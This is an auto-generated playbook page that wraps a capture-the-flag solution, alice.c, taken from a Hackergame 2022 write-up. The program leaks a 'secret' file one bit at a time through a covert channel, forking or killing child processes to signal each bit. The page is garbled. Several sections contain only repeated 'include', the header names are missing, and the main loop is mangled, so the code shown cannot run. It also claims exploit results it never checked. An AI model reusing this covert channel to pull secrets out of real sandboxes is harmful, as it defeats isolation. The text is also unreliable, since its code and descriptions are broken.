# alice

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-317E4C0A802C6317`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/cvhc/看不见的彼方/side_channel/alice.c
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/cvhc/看不见的彼方/side_channel/alice.c
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

include  include  include  include  include

## Concept

include  include  include  include  include

## Objective

Use the documented alice script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- alice
- miscellaneous

## Tools

file

## Phases

### analysis: Review the documented script

include  include  include  include  include

**Expected:** The script's inputs and assumptions match the target.

### exploitation: alice

Run the documented alice script with challenge-specific values.

```c
#include 
#include 
#include 
#include 
#include 

pid_t pid_list[512];
int n_proc;

void send0() {
    pid_t pid = pid_list[--n_proc];
    int status;
    //printf("0");
    kill(pid, SIGTERM);
    waitpid(pid, &status, 0);
}

void send1() {
    pid_t pid;
    //printf("1");
    if ((pid = fork()) == 0) {
        sleep(10);
        exit(0);
    } else {
        pid_list[n_proc++] = pid;
    }
}

int main() {
    FILE *fin = fopen("secret", "r");

    for (int i=0; i= 'a' ? c - 'a' + 10 : c - '0';

        for (int j=3; j>=0; j--) {
            usleep(10000);
            if ((c >> j) & 1) send1(); else send0();
        }
    }

    fclose(fin);

    return 0;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/cvhc/看不见的彼方/side_channel/alice.c`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/cvhc/看不见的彼方/side_channel/alice.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
